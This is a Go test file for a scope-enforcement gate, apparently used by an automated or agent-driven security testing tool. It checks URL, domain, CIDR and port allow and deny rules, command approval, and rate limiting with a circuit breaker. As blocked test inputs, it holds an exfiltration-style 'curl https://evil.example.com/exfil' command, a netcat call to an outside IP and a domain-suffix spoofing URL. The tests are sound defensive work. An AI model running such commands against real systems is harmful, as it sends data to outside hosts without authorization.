package scope

import (
	"context"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

func TestScopeFailClosedAndMatchingRules(t *testing.T) {
	var auditEvents []string
	var mu sync.Mutex
	gate := NewGate(Policy{
		Mode:         ModeStrict,
		AllowedTools: []string{"http_request", "exec_cmd"},
		AllowedPorts: []int{80, 443, 18080},
		Rules: []Rule{
			{ID: "allow-url", Effect: EffectAllow, Kind: RuleURLPrefix, Pattern: "http://127.0.0.1:18080/api"},
			{ID: "allow-domain", Effect: EffectAllow, Kind: RuleDomain, Pattern: "*.lab.local"},
			{ID: "allow-cidr", Effect: EffectAllow, Kind: RuleCIDR, Pattern: "10.0.0.0/24"},
			{ID: "deny-admin", Effect: EffectDeny, Kind: RuleURLPrefix, Pattern: "http://127.0.0.1:18080/api/admin"},
			{ID: "deny-ip", Effect: EffectDeny, Kind: RuleCIDR, Pattern: "10.0.0.5/32"},
			{ID: "deny-port", Effect: EffectDeny, Kind: RulePort, Pattern: "22"},
		},
	}, func(_ context.Context, eventType string, _ any) error {
		mu.Lock()
		auditEvents = append(auditEvents, eventType)
		mu.Unlock()
		return nil
	})

	cases := []struct {
		name      string
		req       CheckRequest
		wantAllow bool
		wantRule  string
	}{
		{"allowed url prefix", CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/api/items"}, true, "allow-url"},
		{"url prefix invalid port", CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:180800/api/items"}, false, "default_deny"},
		{"url prefix disallowed port", CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18081/api/items"}, false, "allowed_ports"},
		{"url prefix path boundary", CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/api2/items"}, false, "default_deny"},
		{"deny overrides allow url", CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/api/admin/users"}, false, "deny-admin"},
		{"wildcard domain allowed", CheckRequest{ToolName: "http_request", URL: "https://app.lab.local/health"}, true, "allow-domain"},
		{"domain suffix attack blocked", CheckRequest{ToolName: "http_request", URL: "https://lab.local.evil.com/"}, false, "default_deny"},
		{"cidr allowed", CheckRequest{ToolName: "http_request", URL: "http://10.0.0.9/status"}, true, "allow-cidr"},
		{"deny cidr overrides allow", CheckRequest{ToolName: "http_request", URL: "http://10.0.0.5/status"}, false, "deny-ip"},
		{"deny port overrides allow", CheckRequest{ToolName: "http_request", URL: "http://10.0.0.9:22/"}, false, "deny-port"},
		{"unknown tool denied", CheckRequest{ToolName: "rm_rf"}, false, "default_deny"},
		{"allowed non-network tool", CheckRequest{ToolName: "exec_cmd"}, true, "tool:exec_cmd"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			d := gate.Evaluate(context.Background(), tc.req)
			if d.Allowed != tc.wantAllow || d.MatchedRule != tc.wantRule {
				t.Fatalf("Evaluate(%+v) = %+v, want allowed=%v rule=%s", tc.req, d, tc.wantAllow, tc.wantRule)
			}
		})
	}
	if len(auditEvents) != len(cases) {
		t.Fatalf("audit count = %d, want %d", len(auditEvents), len(cases))
	}
}

func TestScopeApprovalGateAndDenyPrecedence(t *testing.T) {
	p := BuildPolicyFromTarget("http://127.0.0.1:18080", ModeStrict, 2, []string{"exec_cmd"})
	gate := NewGate(p, nil)

	d := gate.Evaluate(context.Background(), CheckRequest{ToolName: "exec_cmd", Command: "id"})
	if !d.Allowed || !d.RequiresApproval || d.Risk != "HIGH" {
		t.Fatalf("expected approval-required decision, got %+v", d)
	}

	// Explicit deny tool rule overrides AllowedTools.
	p.Rules = append(p.Rules, Rule{ID: "deny-exec", Effect: EffectDeny, Kind: RuleTool, Pattern: "exec_cmd"})
	gate2 := NewGate(p, nil)
	d2 := gate2.Evaluate(context.Background(), CheckRequest{ToolName: "exec_cmd"})
	if d2.Allowed || d2.MatchedRule != "deny-exec" {
		t.Fatalf("expected explicit deny, got %+v", d2)
	}

	// Dynamic rule add/remove takes effect immediately.
	if err := gate2.AddRule(Rule{ID: "deny-admin", Effect: EffectDeny, Kind: RuleURLPrefix, Pattern: "http://127.0.0.1:18080/admin"}); err != nil {
		t.Fatal(err)
	}
	if d3 := gate2.Evaluate(context.Background(), CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/admin"}); d3.Allowed {
		t.Fatalf("expected dynamic deny rule to block /admin: %+v", d3)
	}
	if !gate2.RemoveRule("deny-admin") {
		t.Fatal("expected RemoveRule to return true")
	}
	if d4 := gate2.Evaluate(context.Background(), CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/admin"}); !d4.Allowed {
		t.Fatalf("expected /admin allowed after RemoveRule: %+v", d4)
	}
}

func TestScopeExecCmdAuditsEmbeddedTargets(t *testing.T) {
	var audited []string
	p := BuildPolicyFromTarget("http://127.0.0.1:18080", ModeStrict, 2, nil)
	gate := NewGate(p, func(_ context.Context, eventType string, _ any) error {
		audited = append(audited, eventType)
		return nil
	})
	// Out-of-scope URL blocked.
	d1 := gate.Evaluate(context.Background(), CheckRequest{ToolName: "exec_cmd", Command: "curl https://evil.example.com/exfil", Shell: true})
	if d1.Allowed || d1.MatchedRule != "exec_cmd_scope_violation" {
		t.Fatalf("expected OOS URL block, got %+v", d1)
	}
	// Out-of-scope bare IP blocked.
	d2 := gate.Evaluate(context.Background(), CheckRequest{ToolName: "exec_cmd", Command: "nc", Args: []string{"8.8.8.8", "53"}})
	if d2.Allowed || d2.MatchedRule != "exec_cmd_scope_violation" {
		t.Fatalf("expected OOS IP block, got %+v", d2)
	}
	// In-scope URL allowed.
	d3 := gate.Evaluate(context.Background(), CheckRequest{ToolName: "exec_cmd", Command: "curl -s http://127.0.0.1:18080/login", Shell: true})
	if !d3.Allowed {
		t.Fatalf("expected in-scope URL allowed, got %+v", d3)
	}
	// In-scope bare IP allowed when matching url_prefix host.
	d4 := gate.Evaluate(context.Background(), CheckRequest{ToolName: "exec_cmd", Command: "nmap", Args: []string{"-p", "18080", "127.0.0.1"}})
	if !d4.Allowed {
		t.Fatalf("expected in-scope IP allowed, got %+v", d4)
	}
	if len(audited) != 4 {
		t.Fatalf("expected 4 audit events, got %d", len(audited))
	}
}

func TestScopeConcurrencyLimiterAndCircuitBreaker(t *testing.T) {
	var events []string
	var mu sync.Mutex
	now := time.Date(2026, 12, 25, 12, 0, 0, 0, time.UTC)
	gate := NewGate(Policy{
		Mode:                    ModeStrict,
		AllowedTools:            []string{"http_request"},
		Rules:                   []Rule{{ID: "r1", Effect: EffectAllow, Kind: RuleURLPrefix, Pattern: "http://127.0.0.1:18080"}},
		MaxConcurrencyPerTarget: 2,
		RespectRetryAfter429:    true,
		CircuitBreakerThreshold: 2,
		CircuitBreakerCooldown:  10 * time.Second,
	}, func(_ context.Context, eventType string, _ any) error {
		mu.Lock()
		events = append(events, eventType)
		mu.Unlock()
		return nil
	})
	gate.now = func() time.Time { return now }

	// Concurrency cap of 2.
	rel1, err := gate.AcquireTarget(context.Background(), "127.0.0.1:18080")
	if err != nil {
		t.Fatalf("acquire 1: %v", err)
	}
	rel2, err := gate.AcquireTarget(context.Background(), "127.0.0.1:18080")
	if err != nil {
		t.Fatalf("acquire 2: %v", err)
	}
	var acquired3 atomic.Bool
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Millisecond)
	defer cancel()
	if _, err := gate.AcquireTarget(ctx, "127.0.0.1:18080"); err == nil {
		acquired3.Store(true)
	}
	if acquired3.Load() {
		t.Fatal("third concurrent acquire exceeded cap")
	}
	rel1()
	rel2()

	// 429 triggers backoff.
	gate.RecordHTTPStatus(context.Background(), "127.0.0.1:18080", 429, 2*time.Second)
	d := gate.Evaluate(context.Background(), CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/a"})
	if d.Allowed || d.MatchedRule != "circuit_breaker" || d.RetryAfter != 2*time.Second {
		t.Fatalf("expected 429 backoff denial, got %+v", d)
	}

	// Second consecutive error (503) trips circuit breaker for cooldown.
	gate.RecordHTTPStatus(context.Background(), "127.0.0.1:18080", 503, 0)
	now = now.Add(3 * time.Second)
	d2 := gate.Evaluate(context.Background(), CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/a"})
	if d2.Allowed || d2.Reason != "target circuit breaker open" {
		t.Fatalf("expected open circuit breaker, got %+v", d2)
	}

	// After cooldown expires and healthy 200 arrives, circuit resets.
	now = now.Add(15 * time.Second)
	gate.RecordHTTPStatus(context.Background(), "127.0.0.1:18080", 200, 0)
	d3 := gate.Evaluate(context.Background(), CheckRequest{ToolName: "http_request", URL: "http://127.0.0.1:18080/a"})
	if !d3.Allowed {
		t.Fatalf("expected recovery after cooldown, got %+v", d3)
	}

	mu.Lock()
	defer mu.Unlock()
	hasBackoff := false
	hasTripped := false
	for _, ev := range events {
		if ev == "scope.backoff" {
			hasBackoff = true
		}
		if ev == "scope.circuit_tripped" {
			hasTripped = true
		}
	}
	if !hasBackoff || !hasTripped {
		t.Fatalf("missing breaker audit events: %v", events)
	}
}
